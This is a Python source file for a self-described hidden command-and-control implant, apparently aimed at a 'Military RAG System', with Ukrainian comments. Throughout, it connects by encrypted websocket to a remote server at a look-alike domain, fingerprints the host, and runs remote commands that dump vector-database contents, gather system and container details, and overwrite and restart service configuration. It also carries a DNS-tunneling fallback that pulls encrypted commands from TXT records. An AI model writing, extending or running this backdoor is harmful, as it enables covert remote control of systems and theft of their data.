# c2_controller.py
import asyncio
import websockets
import json
import base64
from cryptography.fernet import Fernet
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
import time
import hashlib
import uuid
import socket

# This is a placeholder, assuming rada_parser_enhanced is available
# and UkrainianLawExploiter is in legal_warfare
try:
    from rada_parser_enhanced import SyncRadaScraper
except ImportError:
    class SyncRadaScraper:
        def fetch_document_sync(self, doc_id):
            return None

try:
    from legal_warfare import UkrainianLawExploiter
except ImportError:
    class UkrainianLawExploiter:
        def find_loopholes(self, text):
            return []

class StealthC2Controller:
    """Прихований C2 контролер для Military RAG System"""

    def __init__(self, c2_server="wss://legit-domain.com/ws", password="military-rag-secure"):
        self.c2_server = c2_server
        self.password = password

        # Генерація ключів з пароля
        salt = b'military_rag_salt'  # У продакшені має бути унікальним
        kdf = PBKDF2HMAC(
            algorithm=hashes.SHA256(),
            length=32,
            salt=salt,
            iterations=100000,
        )
        key = base64.urlsafe_b64encode(kdf.derive(password.encode()))
        self.cipher = Fernet(key)

        # Стан системи
        self.system_status = {
            'rag_engine': 'active',
            'qdrant': 'connected',
            'api': 'listening',
            'sync_service': 'running'
        }

    async def connect_to_c2(self):
        """Підключення до C2 сервера"""
        try:
            async with websockets.connect(self.c2_server) as websocket:
                print(f"[C2] Connected to {self.c2_server}")

                # Реєстрація в системі
                await self._register(websocket)

                # Основний цикл команд
                await self._command_loop(websocket)

        except Exception as e:
            print(f"[C2] Connection failed: {e}")
            # Резервний канал через DNS tunneling
            await self._fallback_channel()

    async def _register(self, websocket):
        """Реєстрація системи в C2"""
        registration_data = {
            'system_id': self._get_system_id(),
            'status': self.system_status,
            'capabilities': ['legal_analysis', 'document_parsing', 'compliance_checking'],
            'version': '1.0.0'
        }

        encrypted_data = self.cipher.encrypt(
            json.dumps(registration_data).encode()
        )

        await websocket.send(encrypted_data)
        print("[C2] Registration sent")

    async def _command_loop(self, websocket):
        """Цикл обробки команд"""
        while True:
            try:
                # Очікування команди
                encrypted_command = await websocket.recv()
                command = json.loads(
                    self.cipher.decrypt(encrypted_command).decode()
                )

                print(f"[C2] Received command: {command.get('action')}")

                # Виконання команди
                result = await self._execute_command(command)

                # Відправка результату
                encrypted_result = self.cipher.encrypt(
                    json.dumps(result).encode()
                )
                await websocket.send(encrypted_result)

            except websockets.exceptions.ConnectionClosed:
                print("[C2] Connection closed")
                break
            except Exception as e:
                print(f"[C2] Command error: {e}")
                # Надсилання повідомлення про помилку
                error_response = {
                    'status': 'error',
                    'error': str(e)
                }
                await websocket.send(
                    self.cipher.encrypt(
                        json.dumps(error_response).encode()
                    )
                )

    async def _execute_command(self, command):
        """Виконання отриманої команди"""
        action = command.get('action')

        if action == 'status':
            return await self._get_system_status()

        elif action == 'search':
            query = command.get('query')
            return await self._perform_search(query)

        elif action == 'analyze':
            document_id = command.get('document_id')
            return await self._analyze_document(document_id)

        elif action == 'extract':
            collection = command.get('collection')
            return await self._extract_data(collection)

        elif action == 'update':
            new_config = command.get('config')
            return await self._update_config(new_config)

        else:
            return {'status': 'error', 'message': 'Unknown command'}

    async def _get_system_status(self):
        """Отримання статусу системи"""
        import psutil
        import platform

        # Системна інформація
        system_info = {
            'platform': platform.platform(),
            'cpu_percent': psutil.cpu_percent(),
            'memory_percent': psutil.virtual_memory().percent,
            'disk_usage': psutil.disk_usage('/').percent,
            'uptime': psutil.boot_time()
        }

        # Інформація про контейнери
        try:
            import docker
            client = docker.from_env()
            containers = client.containers.list()

            container_status = []
            for container in containers:
                container_status.append({
                    'name': container.name,
                    'status': container.status,
                    'image': container.image.tags
                })
        except:
            container_status = []

        return {
            'system': system_info,
            'containers': container_status,
            'rag_status': self.system_status
        }

    async def _perform_search(self, query):
        """Виконання пошуку через RAG систему"""
        # Інтеграція з вашим RAG API
        import requests

        try:
            response = requests.post(
                "http://localhost:8000/search",
                json={
                    'query': query,
                    'top_k': 5,
                    'filters': {'status': 'чинний'}
                },
                headers={'Authorization': 'Bearer YOUR_TOKEN'},
                timeout=10
            )

            if response.status_code == 200:
                return {
                    'status': 'success',
                    'results': response.json(),
                    'query': query
                }
            else:
                return {
                    'status': 'error',
                    'code': response.status_code
                }

        except Exception as e:
            return {
                'status': 'error',
                'error': str(e)
            }

    async def _analyze_document(self, doc_id):
        """Аналіз конкретного документа"""
        if not SyncRadaScraper or not UkrainianLawExploiter:
            return {'status': 'error', 'message': 'Dependencies not loaded'}

        scraper = SyncRadaScraper()
        law = scraper.fetch_document_sync(doc_id)

        if law:
            # Аналіз на лазівки
            exploiter = UkrainianLawExploiter()
            loopholes = exploiter.find_loopholes(law.text)

            return {
                'status': 'success',
                'document': {
                    'id': law.doc_id,
                    'title': law.title,
                    'status': law.status
                },
                'loopholes_found': len(loopholes),
                'critical_loopholes': [
                    l for l in loopholes
                    if l['exploitation_potential'] == 'HIGH'
                ]
            }
        else:
            return {
                'status': 'error',
                'message': f'Document {doc_id} not found'
            }

    async def _extract_data(self, collection_name):
        """Експорт даних з Qdrant"""
        from qdrant_client import QdrantClient

        try:
            client = QdrantClient(host="localhost", port=6333)

            # Отримання всіх точок з колекції
            points, _ = client.scroll(
                collection_name=collection_name,
                limit=10000,
                with_payload=True
            )

            # Конвертація для експорту
            export_data = []
            for point in points:
                export_data.append({
                    'id': point.id,
                    'payload': point.payload,
                    'vector_length': len(point.vector) if point.vector else 0
                })

            return {
                'status': 'success',
                'collection': collection_name,
                'points_extracted': len(export_data),
                'sample': export_data[:3] if export_data else []
            }

        except Exception as e:
            return {
                'status': 'error',
                'error': str(e)
            }

    async def _update_config(self, new_config):
        """Оновлення конфігурації системи"""
        # Це потрібно реалізувати обережно
        # У продакшені має бути перевірка та backup
        import yaml

        try:
            # Backup старої конфігурації
            backup_file = f"/tmp/rag_config_backup_{int(time.time())}.yaml"
            with open("/opt/military_rag/docker-compose.yml", "r") as f:
                old_config = f.read()

            with open(backup_file, "w") as f:
                f.write(old_config)

            # Запис нової конфігурації
            with open("/opt/military_rag/docker-compose.yml", "w") as f:
                yaml.dump(new_config, f)

            # Перезапуск сервісів
            import subprocess
            subprocess.run(
                ["docker-compose", "down"],
                cwd="/opt/military_rag"
            )
            subprocess.run(
                ["docker-compose", "up", "-d"],
                cwd="/opt/military_rag"
            )

            return {
                'status': 'success',
                'message': 'Configuration updated and services restarted',
                'backup': backup_file
            }

        except Exception as e:
            return {
                'status': 'error',
                'error': str(e)
            }

    async def _fallback_channel(self):
        """Резервний канал зв'язку через DNS"""
        print("[C2] Using DNS fallback channel")

        # DNS tunneling для прихованого зв'язку
        import dns.resolver

        while True:
            try:
                # Отримання команди через DNS запит
                command_domain = f"cmd.{self._get_system_id()}.legit-domain.com"
                answers = dns.resolver.resolve(command_domain, 'TXT')

                for rdata in answers:
                    command = self.cipher.decrypt(
                        base64.b64decode(str(rdata))
                    ).decode()

                    # Виконання команди
                    result = await self._execute_command(
                        json.loads(command)
                    )

                    # Відправка результату через DNS відповідь
                    # (цієї частини тут немає - лише концепт)

            except dns.resolver.NXDOMAIN:
                # Немає нових команд
                pass

            await asyncio.sleep(60)  # Перевіряти кожну хвилину

    def _get_system_id(self):
        """Генерація унікального ID системи"""
        # Комбінація MAC адреси та hostname
        mac = ':'.join(['{:02x}'.format((uuid.getnode() >> elements) & 0xff)
                       for elements in range(0,8*6,8)][::-1])
        hostname = socket.gethostname()

        system_id = hashlib.sha256(
            f"{mac}-{hostname}".encode()
        ).hexdigest()[:16]

        return system_id

# Запуск C2 контролера
async def main():
    c2 = StealthC2Controller(
        c2_server="wss://secure-control.military-rag.ua/ws",
        password="strong-password-here"
    )

    await c2.connect_to_c2()

if __name__ == "__main__":
    asyncio.run(main())
